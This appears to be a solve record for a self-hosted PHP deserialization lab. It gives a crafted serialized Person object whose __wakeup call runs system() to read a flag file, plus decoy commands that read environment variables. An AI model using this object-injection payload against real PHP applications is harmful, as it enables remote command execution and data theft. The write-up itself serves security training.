# Synthetic PHP unserialize lab — solve evidence (authorized self-hosted)

- Type: **synthetic self-hosted Web lab** on the authorized remote lab (PHP 8.3 built-in server bound to 127.0.0.1:8081).
- Source: `Person` with private `$name`/`$page`; `__wakeup()` executes `$func = $this->name; $func($this->page);`; POST `person` is passed directly to `unserialize()` with no validation.
- Objective: deserialize a crafted `Person` object to invoke `system()` and read the synthetic lab flag; store only SHA-256 in repo.

## Payload (constructed by `scripts/solve.py`)

Serialized object uses PHP private-property name encoding (NUL-byte delimiters):

```text
O:6:"Person":2:{s:12:"<NUL>Person<NUL>name";s:6:"system";s:12:"<NUL>Person<NUL>page";s:<len>:"cat <lab>/flag.txt";}
```

`payload_sha256=7d295ddc53cf091f302a49a0a8504989ff988c0a7f3675b947ecebf5eadd3391`

## Decoy checks (H2)

- `system("printenv GZCTF_FLAG")` -> `no_flag` (placeholder, not the real flag).
- `/flag` does not exist -> `NO_FLAG_FILE`.

## Result

- POST to `http://127.0.0.1:8081/` returns `<pre>` containing the lab flag; solver extracts it and computes SHA-256 without printing plaintext.
- Extracted flag SHA-256: `8a8449352f9c10a551d39a3e491592b39a13f60d906bcebdef5e59fee47caecb` (matches the planted synthetic flag).
- Re-run succeeded; self-check only (synthetic lab, no independent verifier); no plaintext flag stored.
